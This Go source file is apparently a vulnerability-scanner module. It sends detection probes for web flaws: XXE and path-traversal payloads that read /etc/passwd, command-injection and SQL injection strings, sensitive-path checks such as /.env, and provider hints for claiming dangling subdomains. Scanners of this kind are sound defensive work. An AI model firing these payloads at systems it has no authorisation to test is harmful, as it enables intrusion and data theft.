package probe

// Class checks for Step 9. Each check is bounded (a handful of requests),
// deterministic, and reports hit|miss|inconclusive|error — never writes
// findings. "hit" means the observable signal fired; confirmation belongs to
// verify_finding.

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/Autumn-27/artex/verification"
)

// Registry maps class name → check. Unknown classes error at the tool layer.
var Checks = map[string]func(context.Context, *Env, Spec) *Result{
	"exposure":            checkExposure,
	"graphql_introspect":  checkGraphQL,
	"cors":                checkCORS,
	"crlf":                checkCRLF,
	"open_redirect":       checkOpenRedirect,
	"hpp":                 checkHPP,
	"ssti":                checkSSTI,
	"xxe":                 checkXXE,
	"lfi":                 checkLFI,
	"cmdi":                checkCmdi,
	"sqli_error":          checkSQLError,
	"deserialization":     checkDeserialization,
	"prototype_pollution": checkProtoPollution,
	"cache_poison":        checkCachePoison,
	"subdomain_takeover":  checkSubdomainTakeover,
}

// ClassNames lists the supported classes for tool descriptions.
func ClassNames() []string {
	out := make([]string, 0, len(Checks))
	for k := range Checks {
		out = append(out, k)
	}
	return out
}

func newResult(class string, spec Spec) *Result {
	return &Result{Class: class, Endpoint: spec.URL, Param: spec.Param, Hits: []Hit{}}
}

func (r *Result) add(probe, verdict, signal, detail string) {
	r.Hits = append(r.Hits, Hit{Probe: probe, Verdict: verdict, Signal: signal, Detail: detail})
}

// send injects value at spec's location and transmits; errors become error hits.
func (e *Env) sendInj(ctx context.Context, spec Spec, value string, probe string, r *Result) (verification.Response, bool) {
	req, err := spec.WithParam(value)
	if err != nil {
		r.add(probe, "error", "injection failed", err.Error())
		return verification.Response{}, false
	}
	resp, err := e.Send(ctx, req)
	if err != nil {
		r.add(probe, "error", "request failed", err.Error())
		return verification.Response{}, false
	}
	return resp, true
}

func bodyString(resp verification.Response) string {
	return string(resp.Body)
}

// ---------- exposure: well-known sensitive paths ----------

var exposurePaths = []struct {
	path, sig string
}{
	{"/.git/HEAD", "ref: refs/heads/"},
	{"/.git/config", "[core]"},
	{"/.env", "="},
	{"/actuator", ""},
	{"/actuator/health", `"status"`},
	{"/actuator/env", `"propertySources"`},
	{"/swagger.json", `"swagger"`},
	{"/openapi.json", `"openapi"`},
	{"/api-docs", `"swagger"`},
	{"/server-status", "Apache Status"},
	{"/elmah.axd", "Error log"},
	{"/.well-known/security.txt", "Contact:"},
}

func checkExposure(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("exposure", spec)
	base := spec.URL
	u, err := url.Parse(base)
	if err != nil {
		r.add("parse", "error", "bad url", err.Error())
		return r
	}
	for _, p := range exposurePaths {
		u2 := *u
		u2.Path = strings.TrimSuffix(u.Path, "/") + p.path
		req := verification.Request{Method: http.MethodGet, URL: u2.String(), Header: spec.Header, NoRedirect: true}
		resp, err := e.Send(ctx, req)
		if err != nil {
			r.add(p.path, "error", "request failed", err.Error())
			continue
		}
		if resp.Status == 200 {
			body := bodyString(resp)
			if p.sig == "" || strings.Contains(body, p.sig) {
				r.add(p.path, "hit", fmt.Sprintf("%d + signature", resp.Status), truncate(body, 160))
			} else {
				r.add(p.path, "inconclusive", fmt.Sprintf("%d without expected signature", resp.Status), truncate(body, 120))
			}
		} else {
			r.add(p.path, "miss", fmt.Sprintf("status %d", resp.Status), "")
		}
	}
	return r
}

// ---------- graphql introspection ----------

func checkGraphQL(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("graphql_introspect", spec)
	body := []byte(`{"query":"{__schema{queryType{name}mutationType{name}}}"}`)
	req := verification.Request{Method: http.MethodPost, URL: spec.URL, Header: spec.Header, Body: body, NoRedirect: true}
	if req.Header == nil {
		req.Header = http.Header{}
	}
	req.Header.Set("Content-Type", "application/json")
	resp, err := e.Send(ctx, req)
	if err != nil {
		r.add("introspect", "error", "request failed", err.Error())
		return r
	}
	b := bodyString(resp)
	if strings.Contains(b, "__schema") && strings.Contains(b, "queryType") {
		r.add("introspection", "hit", "schema types returned", truncate(b, 200))
	} else if resp.Status == 200 {
		r.add("introspection", "miss", "200 without schema", truncate(b, 120))
	} else {
		r.add("introspection", "miss", fmt.Sprintf("status %d", resp.Status), "")
	}
	return r
}

// ---------- CORS ----------

func checkCORS(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("cors", spec)
	const evil = "https://artex-cors-check.invalid"
	req, _ := spec.WithParam(evil)
	if req.Header == nil {
		req.Header = http.Header{}
	}
	req.Header.Set("Origin", evil)
	resp, err := e.Send(ctx, req)
	if err != nil {
		r.add("origin-reflect", "error", "request failed", err.Error())
		return r
	}
	acao := resp.Header.Get("Access-Control-Allow-Origin")
	acac := resp.Header.Get("Access-Control-Allow-Credentials")
	if acao == evil {
		if strings.EqualFold(acac, "true") {
			r.add("origin-reflect", "hit", "ACAO reflects arbitrary origin + ACAC:true", "credentialed cross-origin read possible")
		} else {
			r.add("origin-reflect", "hit", "ACAO reflects arbitrary origin", "cross-origin read without credentials")
		}
	} else if acao == "*" {
		r.add("origin-reflect", "miss", "ACAO:* (no credentials possible)", "")
	} else {
		r.add("origin-reflect", "miss", "origin not reflected", acao)
	}
	return r
}

// ---------- CRLF ----------

var crlfRe = regexp.MustCompile(`(?i)x-injected\s*:`)

func checkCRLF(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("crlf", spec)
	resp, ok := e.sendInj(ctx, spec, "%0d%0aX-Injected:%20yes", "header-inject", r)
	if !ok {
		return r
	}
	if crlfRe.MatchString(fmt.Sprintf("%v", resp.Header)) || crlfRe.MatchString(bodyString(resp)) {
		r.add("crlf", "hit", "injected header present in response", "")
	} else {
		r.add("crlf", "miss", "no injected header observed", "")
	}
	return r
}

// ---------- open redirect ----------

func checkOpenRedirect(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("open_redirect", spec)
	const dest = "https://artex-redirect-check.invalid/"
	resp, ok := e.sendInj(ctx, spec, dest, "external-url", r)
	if !ok {
		return r
	}
	loc := resp.Header.Get("Location")
	if resp.Status >= 300 && resp.Status < 400 && strings.Contains(loc, "artex-redirect-check.invalid") {
		r.add("redirect", "hit", fmt.Sprintf("%d → %s", resp.Status, loc), "")
	} else if strings.Contains(bodyString(resp), "artex-redirect-check.invalid") {
		r.add("redirect", "hit", "payload reflected (meta/js redirect candidate)", truncate(bodyString(resp), 160))
	} else {
		r.add("redirect", "miss", fmt.Sprintf("status %d, location %q", resp.Status, loc), "")
	}
	return r
}

// ---------- HPP ----------

func checkHPP(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("hpp", spec)
	if spec.Location != "" && spec.Location != "query" {
		r.add("hpp", "inconclusive", "HPP applies to query params", "")
		return r
	}
	// Send param twice with distinct markers; look for which one reflects.
	u, err := url.Parse(spec.URL)
	if err != nil {
		r.add("parse", "error", "bad url", err.Error())
		return r
	}
	q := u.Query()
	q.Add(spec.Param, "hppfirst")
	q.Add(spec.Param, "hppsecond")
	u.RawQuery = q.Encode()
	req := verification.Request{Method: spec.Method, URL: u.String(), Header: spec.Header, Body: spec.Body, NoRedirect: true}
	if req.Method == "" {
		req.Method = http.MethodGet
	}
	resp, err := e.Send(ctx, req)
	if err != nil {
		r.add("hpp", "error", "request failed", err.Error())
		return r
	}
	b := bodyString(resp)
	hasFirst, hasSecond := strings.Contains(b, "hppfirst"), strings.Contains(b, "hppsecond")
	switch {
	case hasFirst && hasSecond:
		r.add("hpp", "hit", "both values reflected — server concatenates duplicates", "")
	case hasSecond && !hasFirst:
		r.add("hpp", "hit", "last value wins", "")
	case hasFirst && !hasSecond:
		r.add("hpp", "hit", "first value wins", "")
	default:
		r.add("hpp", "inconclusive", "no marker reflected — cannot observe parser", "")
	}
	return r
}

// ---------- SSTI ----------

var sstiProbes = []struct {
	name, payload, want string
}{
	{"jinja2", "{{7*7}}", "49"},
	{"twig", "{{7*7}}", "49"},
	{"freemarker", "${7*7}", "49"},
	{"erb", "<%= 7*7 %>", "49"},
	{"smarty", "{$smarty.version}", "Smarty"},
}

func checkSSTI(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("ssti", spec)
	// Baseline: send a benign marker to know the reflection context.
	base, err := spec.WithParam("sstiprobe")
	if err == nil {
		if resp, err := e.Send(ctx, base); err == nil {
			_ = resp
		}
	}
	for _, p := range sstiProbes {
		resp, ok := e.sendInj(ctx, spec, p.payload, p.name, r)
		if !ok {
			continue
		}
		b := bodyString(resp)
		if strings.Contains(b, p.want) {
			r.add(p.name, "hit", "expression evaluated", p.payload+" → "+p.want)
		} else {
			r.add(p.name, "miss", "no evaluation", "")
		}
	}
	return r
}

// ---------- XXE ----------

func checkXXE(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("xxe", spec)
	if spec.Location != "body" && spec.Location != "json" {
		r.add("xxe", "inconclusive", "XXE needs a body/xml injection point", "")
		return r
	}
	payloads := []struct{ name, body, sig string }{
		{"file-read", `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>`, "root:"},
		{"param-entity", `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "file:///etc/passwd">%p;]><r/>`, "root:"},
	}
	for _, p := range payloads {
		req := verification.Request{Method: spec.Method, URL: spec.URL, Header: spec.Header, Body: []byte(p.body), NoRedirect: true}
		if req.Header == nil {
			req.Header = http.Header{}
		}
		req.Header.Set("Content-Type", "application/xml")
		resp, err := e.Send(ctx, req)
		if err != nil {
			r.add(p.name, "error", "request failed", err.Error())
			continue
		}
		b := bodyString(resp)
		if strings.Contains(b, p.sig) {
			r.add(p.name, "hit", "file content in response", truncate(b, 200))
		} else {
			r.add(p.name, "miss", fmt.Sprintf("status %d, no file content", resp.Status), "")
		}
	}
	return r
}

// ---------- LFI ----------

var lfiProbes = []string{
	"../../../../etc/passwd",
	"../../../../etc/passwd%00",
	"....//....//....//etc/passwd",
	"..%2f..%2f..%2f..%2fetc%2fpasswd",
	"/etc/passwd",
}

func checkLFI(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("lfi", spec)
	for _, p := range lfiProbes {
		resp, ok := e.sendInj(ctx, spec, p, "path-"+fmt.Sprintf("%d", len(r.Hits)), r)
		if !ok {
			continue
		}
		b := bodyString(resp)
		if strings.Contains(b, "root:x:0:0") || strings.Contains(b, "root:.*:0:0") {
			r.add(p, "hit", "passwd content reflected", truncate(b, 200))
		} else {
			r.add(p, "miss", "no file content", "")
		}
	}
	return r
}

// ---------- command injection ----------

var cmdiProbes = []string{";id", "|id", "`id`", "$(id)", ";id;#", "&&id"}
var uidRe = regexp.MustCompile(`uid=\d+`)

func checkCmdi(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("cmdi", spec)
	for _, p := range cmdiProbes {
		resp, ok := e.sendInj(ctx, spec, p, "cmd-"+p, r)
		if !ok {
			continue
		}
		b := bodyString(resp)
		if uidRe.MatchString(b) {
			r.add(p, "hit", "uid= pattern in response", uidRe.FindString(b))
		} else {
			r.add(p, "miss", "no command output", "")
		}
	}
	return r
}

// ---------- sqli error-based ----------

var sqliErrSigs = []string{
	"sql syntax", "mysql_fetch", "ORA-", "PostgreSQL", "SQLite3::", "Microsoft OLE DB",
	"Unclosed quotation", "quoted string not properly terminated", "pg_query()", "mysqli",
	"SQLSTATE", "syntax error at or near",
}

func checkSQLError(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("sqli_error", spec)
	probes := []string{"'", "\"", "')", "\\", "' OR '1'='1", "1' AND '1'='2"}
	for i, p := range probes {
		resp, ok := e.sendInj(ctx, spec, p, fmt.Sprintf("probe-%d", i), r)
		if !ok {
			continue
		}
		b := bodyString(resp)
		sig := ""
		lb := strings.ToLower(b)
		for _, s := range sqliErrSigs {
			if strings.Contains(lb, strings.ToLower(s)) {
				sig = s
				break
			}
		}
		if sig != "" {
			r.add(fmt.Sprintf("probe-%d", i), "hit", "SQL error signature", sig+" | payload: "+p)
		} else {
			r.add(fmt.Sprintf("probe-%d", i), "miss", "no SQL error signature", "")
		}
	}
	return r
}

// ---------- deserialization markers (detection only) ----------

var deserProbes = []struct {
	name, payload, sig string
}{
	{"java-serialized", "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==", ""}, // marker only — real gadget chains are exploit payloads
	{"php-serialized", "O:8:\"stdClass\":0:{}", "stdClass"},
	{"dotnet-viewstate", "__VIEWSTATE", "__VIEWSTATE"},
}

func checkDeserialization(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("deserialization", spec)
	for _, p := range deserProbes {
		resp, ok := e.sendInj(ctx, spec, p.payload, p.name, r)
		if !ok {
			continue
		}
		b := bodyString(resp)
		// Detection signal: marker reflected OR parser error mentioning the format.
		reflected := strings.Contains(b, p.payload) || (p.sig != "" && strings.Contains(b, p.sig))
		errSig := strings.Contains(strings.ToLower(b), "unserialize") || strings.Contains(strings.ToLower(b), "serialization") || strings.Contains(strings.ToLower(b), "stream")
		if reflected {
			r.add(p.name, "hit", "marker reflected — parser may deserialize", truncate(b, 160))
		} else if errSig {
			r.add(p.name, "inconclusive", "deserialization-related error text", truncate(b, 160))
		} else {
			r.add(p.name, "miss", "no signal", "")
		}
	}
	return r
}

// ---------- prototype pollution ----------

func checkProtoPollution(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("prototype_pollution", spec)
	probes := []struct {
		name, param, value string
	}{
		{"query-proto", "__proto__[polluted]", "yes"},
		{"query-constructor", "constructor[prototype][polluted]", "yes"},
	}
	for _, p := range probes {
		// __proto__[x] needs raw bracket syntax — bypass WithParam's q.Set encoding
		// by appending to RawQuery directly.
		u, err := url.Parse(spec.URL)
		if err != nil {
			r.add("parse", "error", "bad url", err.Error())
			return r
		}
		sep := "?"
		if strings.Contains(u.RawQuery, "=") || u.RawQuery != "" {
			sep = "&"
		}
		if u.RawQuery == "" {
			u.RawQuery = p.param + "=" + p.value
		} else {
			u.RawQuery += sep + p.param + "=" + p.value
		}
		req := verification.Request{Method: spec.Method, URL: u.String(), Header: spec.Header, Body: spec.Body, NoRedirect: true}
		if req.Method == "" {
			req.Method = http.MethodGet
		}
		resp, err := e.Send(ctx, req)
		if err != nil {
			r.add(p.name, "error", "request failed", err.Error())
			continue
		}
		b := bodyString(resp)
		if strings.Contains(b, "polluted") || strings.Contains(b, "__proto__") {
			r.add(p.name, "hit", "pollution marker in response", truncate(b, 160))
		} else {
			r.add(p.name, "miss", "no reflection", "")
		}
	}
	// JSON body variant
	if spec.Location == "body" || spec.Location == "json" {
		body := []byte(`{"__proto__":{"polluted":"yes"},"constructor":{"prototype":{"polluted2":"yes"}}}`)
		req := verification.Request{Method: spec.Method, URL: spec.URL, Header: spec.Header, Body: body, NoRedirect: true}
		if req.Header == nil {
			req.Header = http.Header{}
		}
		req.Header.Set("Content-Type", "application/json")
		resp, err := e.Send(ctx, req)
		if err == nil {
			b := bodyString(resp)
			if strings.Contains(b, "polluted") {
				r.add("json-proto", "hit", "pollution marker in response", truncate(b, 160))
			} else {
				r.add("json-proto", "miss", "no reflection", "")
			}
		}
	}
	return r
}

// ---------- cache poisoning (unkeyed header reflection) ----------

func checkCachePoison(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("cache_poison", spec)
	const marker = "artex-cache-check.invalid"
	req, _ := spec.WithParam("x") // baseline shape
	if req.Header == nil {
		req.Header = http.Header{}
	}
	req.Header.Set("X-Forwarded-Host", marker)
	req.Header.Set("X-Forwarded-Scheme", "http")
	resp, err := e.Send(ctx, req)
	if err != nil {
		r.add("unkeyed-header", "error", "request failed", err.Error())
		return r
	}
	b := bodyString(resp)
	if strings.Contains(b, marker) {
		r.add("unkeyed-header", "hit", "X-Forwarded-Host reflected in body", "unkeyed input reaches cached response")
	} else {
		r.add("unkeyed-header", "miss", "header not reflected", "")
	}
	return r
}

// ---------- subdomain takeover (dangling CNAME fingerprint) ----------

// takeoverFP maps CNAME suffix → provider claim URL hint.
var takeoverFP = map[string]string{
	"github.io":             "claim via GitHub Pages repo settings",
	"herokuapp.com":         "claim via Heroku dashboard",
	"herokudns.com":         "claim via Heroku dashboard",
	"s3.amazonaws.com":      "claim via S3 bucket create (name = subdomain)",
	"amazonaws.com":         "check S3/CloudFront ownership",
	"azurewebsites.net":     "claim via Azure app registration",
	"cloudapp.net":          "claim via Azure resource",
	"trafficmanager.net":    "claim via Azure TM profile",
	"blob.core.windows.net": "claim via Azure storage account",
	"cloudfront.net":        "check distribution ownership",
	"fastly.net":            "claim via Fastly service",
	"netlify.app":           "claim via Netlify site",
	"vercel.app":            "claim via Vercel project",
	"surge.sh":              "claim via surge CLI",
	"bitbucket.io":          "claim via Bitbucket Pages",
	"wordpress.com":         "claim via WordPress.com site",
	"ghost.io":              "claim via Ghost(Pro)",
	"zendesk.com":           "claim via Zendesk subdomain",
	"freshdesk.com":         "claim via Freshdesk account",
	"unbouncepages.com":     "claim via Unbounce page",
	"cargo.site":            "claim via Cargo site",
	"shopify.com":           "claim via Shopify store",
	"myshopify.com":         "claim via Shopify store",
	"tilda.ws":              "claim via Tilda site",
	"webflow.io":            "claim via Webflow project",
	"strikingly.com":        "claim via Strikingly site",
	"squarespace.com":       "claim via Squarespace domain connect",
	"fly.dev":               "claim via Fly.io app",
	"render.com":            "claim via Render service",
	"onrender.com":          "claim via Render service",
	"glitch.me":             "claim via Glitch project",
	"repl.co":               "claim via Replit project",
	"firebaseapp.com":       "claim via Firebase Hosting site",
	"web.app":               "claim via Firebase Hosting site",
	"pantheon.io":           "claim via Pantheon site",
	"wpengine.com":          "claim via WP Engine install",
	"kinsta.cloud":          "claim via Kinsta site",
	"flywheel.net":          "claim via Flywheel site",
	"desk.com":              "claim via Desk site",
	"helpscoutdocs.com":     "claim via Help Scout docs",
	"statuspage.io":         "claim via Statuspage",
	"pingdom.com":           "not claimable — verify manually",
}

// takeoverResolver resolves CNAMEs; injectable for tests.
type takeoverResolver interface {
	LookupCNAME(ctx context.Context, host string) (string, error)
}

type netResolver struct{}

func (netResolver) LookupCNAME(ctx context.Context, host string) (string, error) {
	return netLookupCNAME(ctx, host)
}

var takeoverResolve takeoverResolver = netResolver{}

// SetTakeoverResolver swaps the DNS resolver (tests only).
func SetTakeoverResolver(r takeoverResolver) { takeoverResolve = r }

func checkSubdomainTakeover(ctx context.Context, e *Env, spec Spec) *Result {
	r := newResult("subdomain_takeover", spec)
	host := spec.URL
	if u, err := url.Parse(spec.URL); err == nil && u.Host != "" {
		host = u.Hostname()
	}
	if host == "" {
		r.add("cname", "error", "no hostname in url", spec.URL)
		return r
	}
	cname, err := takeoverResolve.LookupCNAME(ctx, host)
	if err != nil {
		r.add("cname", "miss", "no CNAME or resolution failed", err.Error())
		return r
	}
	cname = strings.ToLower(strings.TrimSuffix(cname, "."))
	hit := ""
	hint := ""
	for suffix, h := range takeoverFP {
		if strings.HasSuffix(cname, "."+suffix) || cname == suffix {
			hit = suffix
			hint = h
			break
		}
	}
	if hit == "" {
		r.add("cname", "miss", "CNAME not a known takeover target", cname)
		return r
	}
	// Dangling check: probe the CNAME target — NXDOMAIN-ish or provider 404 page.
	target := "https://" + cname
	req := verification.Request{Method: http.MethodGet, URL: target, Header: spec.Header, NoRedirect: true}
	resp, err := e.Send(ctx, req)
	dangling := false
	detail := ""
	if err != nil {
		dangling = true
		detail = "target unreachable: " + err.Error()
	} else {
		b := strings.ToLower(bodyString(resp))
		prov404 := []string{"there isn't a github pages site", "no such app", "herokucdn.com/error-pages", "bucket does not exist", "404 not found", "project not found"}
		for _, s := range prov404 {
			if strings.Contains(b, s) {
				dangling = true
				detail = "provider 404 signature: " + s
				break
			}
		}
		if !dangling {
			detail = fmt.Sprintf("target responds %d — may still be claimable if unclaimed", resp.Status)
		}
	}
	if dangling {
		r.add("dangling-cname", "hit", fmt.Sprintf("%s → %s (dangling)", host, cname), hint+"; "+detail)
	} else {
		r.add("cname-fingerprint", "inconclusive", fmt.Sprintf("%s → %s (%s)", host, cname, hit), detail+"; "+hint)
	}
	return r
}
